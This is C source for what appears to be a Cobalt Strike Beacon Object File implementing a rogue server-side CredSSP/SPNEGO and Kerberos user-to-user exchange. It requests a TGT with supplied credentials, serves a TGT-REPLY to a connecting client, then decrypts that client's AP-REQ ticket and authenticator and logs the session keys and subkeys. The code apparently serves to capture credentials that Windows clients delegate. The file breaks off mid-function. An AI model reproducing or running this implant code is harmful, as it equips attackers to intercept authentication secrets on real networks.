//dg_server.c - server-side credssp/spnego handling for bof


#include "beacon.h"
#include "dg_server.h"
#include "dg_api.h"
#include "dg_tssspasn1.h"
#include "dg_spnegoasn1.h"
#include "dg_krb5asn1.h"
#include "dg_asn1_core.h"
#include "dg_crypto.h"
#include "dg_krb_flow.h"
#include "dg_ntlm_extract.h"

//fixed acceptor subkey for deterministic behavior
static const uint8_t FIXED_ACCEPTOR_KEY[32] = {
    0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,
    0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f,0x10,
    0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18,
    0x19,0x1a,0x1b,0x1c,0x1d,0x1e,0x1f,0x20
};


//log helpers

static void DgLogHex(const char* label, const uint8_t* data, uint32_t len, uint32_t maxBytes)
{
    if (!data || len == 0) return;
    uint32_t n = (len > maxBytes) ? maxBytes : len;

    char buf[97]; // max 32 bytes * 3 chars
    for (uint32_t i = 0; i < n; i++) {
        buf[i*3] = "0123456789ABCDEF"[data[i] >> 4];
        buf[i*3+1] = "0123456789ABCDEF"[data[i] & 0xF];
        buf[i*3+2] = ' ';
    }
    buf[n*3 > 0 ? n*3-1 : 0] = '\0';

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] %s[%u]: %s", label, len, buf);
}

static void DgLogBuf(const char* label, const DG_BUFFER* buf, uint32_t maxBytes)
{
    if (!buf || !buf->data || buf->length == 0) return;
    DgLogHex(label, buf->data, buf->length, maxBytes);
}


//string helpers

static void wcopy(wchar_t* dst, const wchar_t* src, uint32_t cap)
{
    if (!dst || !cap) return;
    if (!src) { dst[0] = 0; return; }
    uint32_t i;
    for (i = 0; i < cap - 1 && src[i]; i++)
        dst[i] = src[i];
    dst[i] = 0;
}


//server initialization

void DgServerInit(
    DG_SERVER_CTX* ctx,
    const wchar_t* realm,
    const wchar_t* user,
    const wchar_t* pass)
{
    MSVCRT$memset(ctx, 0, sizeof(*ctx));
    wcopy(ctx->realm, realm, 128);
    wcopy(ctx->user, user, 128);
    wcopy(ctx->pass, pass, 256);
    ctx->currentRound = 0;
    ctx->seqNum = 0x12345678;
}

void DgServerFree(DG_SERVER_CTX* ctx)
{
    if (!ctx) return;
    DgBufFree(&ctx->mechlistDer);
    MSVCRT$memset(ctx, 0, sizeof(*ctx));
}


//extract mechtoken/responsetoken from spnego negtokeninit or negtokentarg

BOOL DgSpnegoExtractResponseToken(
    const DG_BUFFER* spnego,
    DG_BUFFER* tokenOut)
{
    DgBufClear(tokenOut);
    if (!spnego || !spnego->data || !spnego->length) return FALSE;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: len=%d first=0x%02X",
        spnego->length, spnego->data[0]);

    //first check if it's wrapped in GSS InitialContextToken (0x60 tag)
    if (spnego->data[0] == 0x60) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: trying InitialNegToken decoder");
        InitialNegToken* init = NULL;
        BOOL decRet = DgSpnegoDecodeInitialNegToken(spnego->data, spnego->length, &init);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: InitialNegToken dec=%d init=%p", decRet, (void*)init);
        if (decRet && init) {
            NegotiationToken* nt = &init->negToken;
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: InitialNegToken choice=%d bitmask=0x%X",
                nt->choice, nt->u.negTokenInit.bit_mask);
            if (nt->choice == negTokenInit_chosen) {
                if ((nt->u.negTokenInit.bit_mask & NegTokenInit_mechToken_present) &&
                    nt->u.negTokenInit.mechToken.value &&
                    nt->u.negTokenInit.mechToken.length > 0)
                {
                    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: InitialNegToken->negTokenInit mechToken len=%d",
                        nt->u.negTokenInit.mechToken.length);
                    DgBufInit(tokenOut, nt->u.negTokenInit.mechToken.length);
                    DgBufAppend(tokenOut, nt->u.negTokenInit.mechToken.value,
                                nt->u.negTokenInit.mechToken.length);
                }
            }
            DgSpnegoFreeInitialNegToken(init);
            return tokenOut->length > 0;
        }
    }

    //decode NegotiationToken (A0 = NegTokenInit, A1 = NegTokenTarg)
    NegotiationToken* nt = NULL;
    if (!DgSpnegoDecodeNegotiationToken(spnego->data, spnego->length, &nt) || !nt) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: DgSpnegoDecodeNegotiationToken failed");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: choice=%d", nt->choice);

    if (nt->choice == negTokenInit_chosen) {
        if ((nt->u.negTokenInit.bit_mask & NegTokenInit_mechToken_present) &&
            nt->u.negTokenInit.mechToken.value &&
            nt->u.negTokenInit.mechToken.length > 0)
        {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: negTokenInit mechToken len=%d",
                nt->u.negTokenInit.mechToken.length);
            DgBufInit(tokenOut, nt->u.negTokenInit.mechToken.length);
            DgBufAppend(tokenOut, nt->u.negTokenInit.mechToken.value,
                        nt->u.negTokenInit.mechToken.length);
        }
    }
    else if (nt->choice == negTokenTarg_chosen) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: negTokenTarg bitmask=0x%X respTok.val=%p respTok.len=%d",
            nt->u.negTokenTarg.bit_mask,
            (void*)nt->u.negTokenTarg.responseToken.value,
            nt->u.negTokenTarg.responseToken.length);
        if ((nt->u.negTokenTarg.bit_mask & responseToken_present) &&
            nt->u.negTokenTarg.responseToken.value &&
            nt->u.negTokenTarg.responseToken.length > 0)
        {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractToken: negTokenTarg responseToken len=%d",
                nt->u.negTokenTarg.responseToken.length);
            DgBufInit(tokenOut, nt->u.negTokenTarg.responseToken.length);
            DgBufAppend(tokenOut, nt->u.negTokenTarg.responseToken.value,
                        nt->u.negTokenTarg.responseToken.length);
        }
    }

    DgSpnegoFreeNegotiationToken(nt);
    return tokenOut->length > 0;
}


//unwrap gss initialcontexttoken to get inner kerberos message

BOOL DgGssUnwrap(
    const DG_BUFFER* gssToken,
    uint16_t* tokIdOut,
    DG_BUFFER* krbMsgOut)
{
    DgBufClear(krbMsgOut);
    if (tokIdOut) *tokIdOut = 0;
    if (!gssToken || !gssToken->data || !gssToken->length) return FALSE;

    const uint8_t* payload = NULL;
    uint32_t payloadLen = 0;
    if (!DgGssSkipOid(gssToken->data, gssToken->length, &payload, &payloadLen)) {
        return FALSE;
    }

    if (payloadLen < 2) return FALSE;
    if (tokIdOut) {
        *tokIdOut = (uint16_t)((payload[0] << 8) | payload[1]);
    }

    uint32_t krbLen = payloadLen - 2;
    if (krbLen > 0) {
        DgBufInit(krbMsgOut, krbLen);
        DgBufAppend(krbMsgOut, payload + 2, krbLen);
    }

    return krbMsgOut->length > 0;
}


//extract spnego from tsrequest

BOOL DgServerExtractSpnego(
    const DG_BUFFER* tsRequest,
    DG_BUFFER* spnegoOut)
{
    DgBufClear(spnegoOut);
    if (!tsRequest || !tsRequest->data || !tsRequest->length) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] ExtractSpnego: null input");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractSpnego: len=%d first=0x%02X",
        tsRequest->length, tsRequest->data[0]);

    uint8_t first = tsRequest->data[0];
    if (first == 0x60 || (first & 0xE0) == 0xA0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractSpnego: direct SPNEGO");
        DgBufInit(spnegoOut, tsRequest->length);
        DgBufAppend(spnegoOut, tsRequest->data, tsRequest->length);
        return TRUE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractSpnego: decoding TSRequest");
    TSRequest* ts = NULL;
    if (!DgTsDecodeRequest(tsRequest->data, tsRequest->length, &ts) || !ts) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] ExtractSpnego: DgTsDecodeRequest failed");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractSpnego: TSReq flags=0x%X ver=%d NegoTokens=%p",
        ts->Flags, ts->Version, (void*)ts->NegoTokens);

    if ((ts->Flags & TSREQUEST_HAS_NEGOTOKENS) && ts->NegoTokens) {
        ASN1octetstring_t* tok = &ts->NegoTokens->NegoToken;
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractSpnego: NegoToken len=%d", tok->length);
        if (tok->value && tok->length > 0) {
            DgBufInit(spnegoOut, tok->length);
            DgBufAppend(spnegoOut, tok->value, tok->length);
            DgTsFreeRequest(ts);
            return TRUE;
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[DG] ExtractSpnego: no NegoTokens");
    }

    DgTsFreeRequest(ts);
    return FALSE;
}


//build tsrequest with negotokens

BOOL DgServerBuildTsRequestWithNego(
    const DG_BUFFER* spnego,
    DG_BUFFER* tsRequestOut)
{
    DgBufClear(tsRequestOut);
    if (!spnego || !spnego->data || !spnego->length) return FALSE;

    NegoData nd;
    MSVCRT$memset(&nd, 0, sizeof(nd));
    nd.NegoToken.value = spnego->data;
    nd.NegoToken.length = spnego->length;

    TSRequest ts;
    MSVCRT$memset(&ts, 0, sizeof(ts));
    ts.Version = 6;
    ts.Flags = TSREQUEST_HAS_NEGOTOKENS;
    ts.NegoTokens = &nd;

    return DgTsEncodeRequest(&ts, tsRequestOut);
}


//build tsrequest with pubkeyauth only

BOOL DgServerBuildTsRequestWithPubKey(
    const DG_BUFFER* pubKeyAuth,
    DG_BUFFER* tsRequestOut)
{
    DgBufClear(tsRequestOut);
    if (!pubKeyAuth || !pubKeyAuth->data || !pubKeyAuth->length) return FALSE;

    TSRequest ts;
    MSVCRT$memset(&ts, 0, sizeof(ts));
    ts.Version = 6;
    ts.Flags = TSREQUEST_HAS_PUBKEYAUTH;
    ts.PubKeyAuth.value = pubKeyAuth->data;
    ts.PubKeyAuth.length = pubKeyAuth->length;

    return DgTsEncodeRequest(&ts, tsRequestOut);
}


//wrap in gss initialcontexttoken

BOOL DgServerWrapGssIct(
    const DG_BUFFER* krbMsg,
    uint16_t tokId,
    BOOL useU2uOid,
    DG_BUFFER* gssOut)
{
    DgBufClear(gssOut);
    if (!krbMsg || !krbMsg->data || !krbMsg->length) return FALSE;

    const uint8_t* oid;
    uint32_t oidLen;
    if (useU2uOid) {
        oid = DG_OID_KERBEROS_U2U;
        oidLen = DG_OID_KERBEROS_U2U_LEN;
    } else {
        oid = DG_OID_KERBEROS;
        oidLen = DG_OID_KERBEROS_LEN;
    }

    DG_BUFFER payload = {0};
    if (!DgBufInit(&payload, 2 + krbMsg->length)) return FALSE;

    uint8_t tidBE[2] = { (uint8_t)(tokId >> 8), (uint8_t)(tokId & 0xFF) };
    DgBufAppend(&payload, tidBE, 2);
    DgBufAppend(&payload, krbMsg->data, krbMsg->length);

    if (!DgBufInit(gssOut, 32 + oidLen + payload.length)) {
        DgBufFree(&payload);
        return FALSE;
    }

    BOOL ok = DgGssWrap(gssOut, oid, oidLen, payload.data, payload.length);
    DgBufFree(&payload);
    return ok;
}


//build spnego negtokenresp

BOOL DgServerBuildNegTokenResp(
    int negResult,
    const DG_BUFFER* responseToken,
    const DG_BUFFER* mechListMic,
    BOOL includeSupportedMech,
    DG_BUFFER* spnegoOut)
{
    DgBufClear(spnegoOut);

    SPNEGO_NEGSTATE negState;
    if (negResult == 0) negState = SPNEGO_accept_completed;
    else if (negResult == 1) negState = SPNEGO_accept_incomplete;
    else negState = SPNEGO_reject;

    const uint8_t* mechOid = NULL;
    uint32_t mechOidLen = 0;
    if (includeSupportedMech) {
        mechOid = DG_OID_MS_KERBEROS;
        mechOidLen = DG_OID_MS_KERBEROS_LEN;
    }

    return DgSpnegoBuildResp(
        spnegoOut,
        negState,
        mechOid, mechOidLen,
        responseToken ? responseToken->data : NULL,
        responseToken ? responseToken->length : 0,
        mechListMic ? mechListMic->data : NULL,
        mechListMic ? mechListMic->length : 0);
}


//read der length at offset, return header size
static BOOL read_der_len(const uint8_t* buf, uint32_t bufLen, uint32_t off,
                         uint32_t* pLen, uint32_t* pHdrLen)
{
    if (off >= bufLen) return FALSE;
    uint8_t b = buf[off];
    if ((b & 0x80) == 0) {
        *pLen = b;
        *pHdrLen = 1;
        return (off + 1 + *pLen <= bufLen);
    }
    uint32_t n = b & 0x7F;
    if (n == 0 || n > 4 || off + 1 + n > bufLen) return FALSE;
    *pLen = 0;
    uint32_t i;
    for (i = 0; i < n; ++i) {
        *pLen = (*pLen << 8) | buf[off + 1 + i];
    }
    *pHdrLen = 1 + n;
    return (off + *pHdrLen + *pLen <= bufLen);
}

BOOL DgServerExtractMechlist(
    const DG_BUFFER* spnego,
    DG_BUFFER* mechlistOut)
{
    DgBufClear(mechlistOut);
    if (!spnego || !spnego->data || spnego->length < 4) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractMechlist: too short len=%d", spnego ? spnego->length : 0);
        return FALSE;
    }

    const uint8_t* p = spnego->data;
    uint32_t len = spnego->length;
    uint32_t vLen, hLen;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractMechlist: first=0x%02X len=%d", p[0], len);

    if (p[0] == 0x60) {
        if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
        uint32_t off = 1 + hLen;
        if (off >= len) return FALSE;

        if (p[off] != 0x06) return FALSE;
        if (!read_der_len(p, len, off + 1, &vLen, &hLen)) return FALSE;
        off += 1 + hLen + vLen;
        if (off >= len) return FALSE;

        p += off;
        len -= off;
    }

    if (len < 2 || p[0] != 0xA0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractMechlist: not NegTokenInit, first=0x%02X", p[0]);
        return FALSE;
    }

    if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
    uint32_t ntOff = 1 + hLen;
    if (ntOff + vLen > len) return FALSE;

    p += ntOff;
    len = vLen;
    if (len < 2 || p[0] != 0x30) return FALSE;

    if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
    uint32_t seqOff = 1 + hLen;
    if (seqOff + vLen > len) return FALSE;

    const uint8_t* content = p + seqOff;
    uint32_t contentLen = vLen;

    if (contentLen < 2 || content[0] != 0xA0) return FALSE;

    if (!read_der_len(content, contentLen, 1, &vLen, &hLen)) return FALSE;
    uint32_t mtOff = 1 + hLen;
    if (mtOff + vLen > contentLen) return FALSE;

    DgBufInit(mechlistOut, vLen);
    DgBufAppend(mechlistOut, content + mtOff, vLen);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ExtractMechlist: len=%d", mechlistOut->length);
    return mechlistOut->length > 0;
}


//build tgt-reply

BOOL DgServerBuildTgtReply(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* asrepDer,
    const DG_BUFFER* ticketDer,
    DG_BUFFER* tgtReplyOut)
{
    (void)ctx;
    (void)asrepDer;
    DgBufClear(tgtReplyOut);
    if (!ticketDer || !ticketDer->data || !ticketDer->length) return FALSE;

    DG_BUFFER content = {0};
    if (!DgBufInit(&content, 16 + ticketDer->length)) return FALSE;

    uint8_t pvno[] = { 0xA0, 0x03, 0x02, 0x01, 0x05 };
    DgBufAppend(&content, pvno, 5);

    uint8_t msgType[] = { 0xA1, 0x03, 0x02, 0x01, 0x11 };
    DgBufAppend(&content, msgType, 5);

    DgBufAppendByte(&content, 0xA2);
    DgBufAppendDerLen(&content, ticketDer->length);
    DgBufAppend(&content, ticketDer->data, ticketDer->length);

    if (!DgBufInit(tgtReplyOut, 8 + content.length)) {
        DgBufFree(&content);
        return FALSE;
    }
    DgBufAppendByte(tgtReplyOut, 0x30);
    DgBufAppendDerLen(tgtReplyOut, content.length);
    DgBufAppend(tgtReplyOut, content.data, content.length);

    DgBufFree(&content);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] TGT-REPLY built, len=%d", tgtReplyOut->length);
    DgLogBuf("TGT-REPLY", tgtReplyOut, 16);
    return TRUE;
}


//build ap-rep

BOOL DgServerBuildApRep(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* authenticator,
    int sessEtype,
    const DG_BUFFER* sessKey,
    DG_BUFFER* apRepOut)
{
    (void)ctx;
    (void)authenticator;
    (void)sessEtype;
    (void)sessKey;
    DgBufClear(apRepOut);
    return FALSE; //stub - needs full implementation
}


//compute mic

BOOL DgServerComputeMic(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* mechlist,
    DG_BUFFER* micOut)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ComputeMic: entering");
    DgBufClear(micOut);
    if (!mechlist || !mechlist->data || !mechlist->length) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] ComputeMic: bad mechlist");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ComputeMic: etype=%d keyLen=%d mechlistLen=%d",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen, mechlist->length);

    BOOL ret = DgSpnegoMakeMic(
        ctx->acceptorEtype,
        ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
        ctx->seqNum,
        mechlist->data, mechlist->length,
        micOut);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] ComputeMic: DgSpnegoMakeMic returned %d", ret);
    return ret;
}


//round 1 tgt-request -> tgt-reply

BOOL DgServerRound1(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* output)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: input len=%d", input ? input->length : 0);

    DgBufClear(output);
    ctx->currentRound = 1;

    DG_BUFFER spnego = {0};
    DgServerExtractSpnego(input, &spnego);
    if (spnego.length > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: spnego len=%d", spnego.length);
        DgLogBuf("R1 spnego", &spnego, 16);
        DgServerExtractMechlist(&spnego, &ctx->mechlistDer);
        if (ctx->mechlistDer.length > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: extracted mechlist len=%d", ctx->mechlistDer.length);
            DgLogBuf("R1 mechlist", &ctx->mechlistDer, 16);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: no SPNEGO (TSSSP initial request)");
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: calling DgKrbProbeAsReq");
    AS_REQ_RESULT asReqResult = {0};
    if (!DgKrbProbeAsReq(ctx->realm, ctx->user, ctx->pass, NULL, TRUE, &asReqResult)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: DgKrbProbeAsReq failed");
        DgBufFree(&spnego);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: asReqResult.kind=%d rawRepDer.len=%d",
        asReqResult.kind, asReqResult.rawRepDer.length);

    if (asReqResult.kind != ASREQ_SUCCESS || asReqResult.rawRepDer.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: AS-REQ not successful");
        DgKrbFreeAsReqResult(&asReqResult);
        DgBufFree(&spnego);
        return FALSE;
    }

    AS_REP_OUTPUT asRepOut = {0};
    if (!DgKrbProcessAsRep(&asReqResult.rawRepDer, ctx->pass, asReqResult.saltUsed, &asRepOut)) {
        DgKrbFreeAsReqResult(&asReqResult);
        DgBufFree(&spnego);
        return FALSE;
    }

    ctx->sessionEtype = asRepOut.sessionEtype;
    ctx->sessionKeyLen = (asRepOut.sessionKey.length < 32) ? asRepOut.sessionKey.length : 32;
    MSVCRT$memcpy(ctx->sessionKey, asRepOut.sessionKey.data, ctx->sessionKeyLen);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: stored session key etype=%d len=%d",
        ctx->sessionEtype, ctx->sessionKeyLen);
    DgLogHex("R1 sessKey", ctx->sessionKey, ctx->sessionKeyLen, 8);
    DgKrbSetU2UAcceptorKey(ctx->sessionEtype, ctx->sessionKey, ctx->sessionKeyLen);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: ticketDer.len=%d", asRepOut.ticketDer.length);
    DG_BUFFER tgtReply = {0};
    if (!DgServerBuildTgtReply(ctx, &asReqResult.rawRepDer, &asRepOut.ticketDer, &tgtReply)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: TGT-REPLY build failed");
        DgKrbFreeAsRepOutput(&asRepOut);
        DgKrbFreeAsReqResult(&asReqResult);
        DgBufFree(&spnego);
        return FALSE;
    }

    DG_BUFFER gssIct = {0};
    if (!DgServerWrapGssIct(&tgtReply, 0x0401, TRUE, &gssIct)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: GSS wrap failed");
        DgBufFree(&tgtReply);
        DgKrbFreeAsRepOutput(&asRepOut);
        DgKrbFreeAsReqResult(&asReqResult);
        DgBufFree(&spnego);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: gssIct.len=%d", gssIct.length);
    DgLogBuf("gssIct", &gssIct, 16);

    DG_BUFFER negTokenResp = {0};
    if (!DgServerBuildNegTokenResp(1, &gssIct, NULL, TRUE, &negTokenResp)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: NegTokenResp build failed");
        DgBufFree(&gssIct);
        DgBufFree(&tgtReply);
        DgKrbFreeAsRepOutput(&asRepOut);
        DgKrbFreeAsReqResult(&asReqResult);
        DgBufFree(&spnego);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: negTokenResp.len=%d", negTokenResp.length);
    DgLogBuf("negTokenResp", &negTokenResp, 16);

    if (!DgServerBuildTsRequestWithNego(&negTokenResp, output)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round1: TSRequest build failed");
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round1: output.len=%d", output->length);
    DgLogBuf("R1 output", output, 16);

    DgBufFree(&negTokenResp);
    DgBufFree(&gssIct);
    DgBufFree(&tgtReply);
    DgKrbFreeAsRepOutput(&asRepOut);
    DgKrbFreeAsReqResult(&asReqResult);
    DgBufFree(&spnego);

    return output->length > 0;
}


//round 2: ap-req -> ap-rep

BOOL DgServerRound2(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* output)
{
    DgBufClear(output);
    ctx->currentRound = 2;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: input len=%d", input ? input->length : 0);

    //1 extract SPNEGO from TSRequest
    DG_BUFFER spnego = {0};
    if (!DgServerExtractSpnego(input, &spnego) || spnego.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: no SPNEGO in input");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: spnego len=%d", spnego.length);

    //1b extract mechlist if not done in R1
    if (ctx->mechlistDer.length == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: mechlist not extracted in R1, trying R2 extraction");
        DgServerExtractMechlist(&spnego, &ctx->mechlistDer);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: extracted mechlist len=%d", ctx->mechlistDer.length);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: using mechlist from R1, len=%d", ctx->mechlistDer.length);
    }

    //2 parse SPNEGO to get responseToken
    DG_BUFFER gssToken = {0};
    if (!DgSpnegoExtractResponseToken(&spnego, &gssToken) || gssToken.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: no responseToken in SPNEGO");
        DgBufFree(&spnego);
        return FALSE;
    }
    DgBufFree(&spnego);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: gssToken len=%d", gssToken.length);

    //3 strip GSS wrapper
    DG_BUFFER apReqDer = {0};
    uint16_t tokId = 0;
    if (!DgGssUnwrap(&gssToken, &tokId, &apReqDer) || apReqDer.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to unwrap GSS token");
        DgBufFree(&gssToken);
        return FALSE;
    }
    DgBufFree(&gssToken);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: AP-REQ len=%d tokId=0x%04X", apReqDer.length, tokId);

    //4 decode AP-REQ
    KERB_AP_REQUEST* apReq = NULL;
    if (!DgKrbDecodeApRequest(apReqDer.data, apReqDer.length, &apReq) || !apReq) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to decode AP-REQ");
        DgBufFree(&apReqDer);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: AP-REQ decoded, ticket etype=%d",
        apReq->ticket.encrypted_part.encryption_type);

    //5 decrypt ticket using session key from round 1
    DG_BUFFER ticketCipher = {0};
    DgBufInit(&ticketCipher, apReq->ticket.encrypted_part.cipher_text.length);
    DgBufAppend(&ticketCipher, apReq->ticket.encrypted_part.cipher_text.value,
                apReq->ticket.encrypted_part.cipher_text.length);

    DG_BUFFER sessionKeyBuf = {0};
    DgBufInit(&sessionKeyBuf, ctx->sessionKeyLen);
    DgBufAppend(&sessionKeyBuf, ctx->sessionKey, ctx->sessionKeyLen);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: decrypting ticket etype=%d keyLen=%d cipherLen=%d",
        ctx->sessionEtype, ctx->sessionKeyLen, ticketCipher.length);
    DgLogHex("R2 sessKey", ctx->sessionKey, ctx->sessionKeyLen, 8);

    DG_BUFFER ticketPlain = {0};
    if (!DgKrbDecrypt(ctx->sessionEtype, KU_AsRepTgsRep, &sessionKeyBuf, &ticketCipher, &ticketPlain)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to decrypt ticket");
        DgBufFree(&ticketCipher);
        DgBufFree(&sessionKeyBuf);
        DgBufFree(&apReqDer);
        DgKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgBufFree(&ticketCipher);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: ticket decrypted, len=%d", ticketPlain.length);
    DgLogBuf("ticketPlain", &ticketPlain, 8);

    //6 decode decrypted ticket
    KERB_ENCRYPTED_TICKET* encTkt = NULL;
    if (!DgKrbDecodeEncryptedTicket(ticketPlain.data, ticketPlain.length, &encTkt) || !encTkt) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to decode ticket");
        DgBufFree(&ticketPlain);
        DgBufFree(&sessionKeyBuf);
        DgBufFree(&apReqDer);
        DgKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgBufFree(&ticketPlain);

    int tktKeyEtype = encTkt->key.keytype;
    uint32_t tktKeyLen = encTkt->key.keyvalue.length;
    uint8_t tktKey[32];
    if (tktKeyLen > 32) tktKeyLen = 32;
    MSVCRT$memcpy(tktKey, encTkt->key.keyvalue.value, tktKeyLen);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: ticket session key etype=%d len=%d", tktKeyEtype, tktKeyLen);
    DgLogHex("tktKey", tktKey, tktKeyLen, 8);
    DgKrbFreeEncryptedTicket(encTkt);

    //7 decrypt authenticator
    DG_BUFFER authCipher = {0};
    DgBufInit(&authCipher, apReq->authenticator.cipher_text.length);
    DgBufAppend(&authCipher, apReq->authenticator.cipher_text.value,
                apReq->authenticator.cipher_text.length);

    int authEtype = apReq->authenticator.encryption_type;
    DgBufFree(&apReqDer);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: authCipher len=%d authEtype=%d tktKeyEtype=%d",
        authCipher.length, authEtype, tktKeyEtype);
    DgLogBuf("authCipher", &authCipher, 8);

    if (authEtype != tktKeyEtype) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: WARNING etype mismatch auth=%d tkt=%d, using auth etype",
            authEtype, tktKeyEtype);
    }

    DG_BUFFER tktKeyBuf = {0};
    DgBufInit(&tktKeyBuf, tktKeyLen);
    DgBufAppend(&tktKeyBuf, tktKey, tktKeyLen);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: decrypting auth with tktKey etype=%d len=%d ku=%d",
        authEtype, tktKeyLen, KU_ApReqAuthenticator);

    DG_BUFFER authPlain = {0};
    if (!DgKrbDecrypt(authEtype, KU_ApReqAuthenticator, &tktKeyBuf, &authCipher, &authPlain)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to decrypt authenticator (etype=%d cipherLen=%d)",
            tktKeyEtype, authCipher.length);
        DgBufFree(&authCipher);
        DgBufFree(&tktKeyBuf);
        DgBufFree(&sessionKeyBuf);
        DgKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgBufFree(&authCipher);
    DgKrbFreeApRequest(apReq);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: authenticator decrypted, len=%d", authPlain.length);

    //8 decode authenticator
    KERB_AUTHENTICATOR* auth = NULL;
    if (!DgKrbDecodeAuthenticator(authPlain.data, authPlain.length, &auth) || !auth) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to decode authenticator");
        DgBufFree(&authPlain);
        DgBufFree(&tktKeyBuf);
        DgBufFree(&sessionKeyBuf);
        return FALSE;
    }
    DgBufFree(&authPlain);

    int initKeyEtype = tktKeyEtype;
    uint8_t initKey[32];
    uint32_t initKeyLen = tktKeyLen;
    MSVCRT$memcpy(initKey, tktKey, tktKeyLen);

    if (auth->bit_mask & KERB_AUTHENTICATOR_subkey_present) {
        initKeyEtype = auth->subkey.keytype;
        initKeyLen = auth->subkey.keyvalue.length;
        if (initKeyLen > 32) initKeyLen = 32;
        MSVCRT$memcpy(initKey, auth->subkey.keyvalue.value, initKeyLen);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: initiator subkey etype=%d len=%d", initKeyEtype, initKeyLen);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: no initiator subkey, using ticket key");
    }

    KERB_TIME ctime;
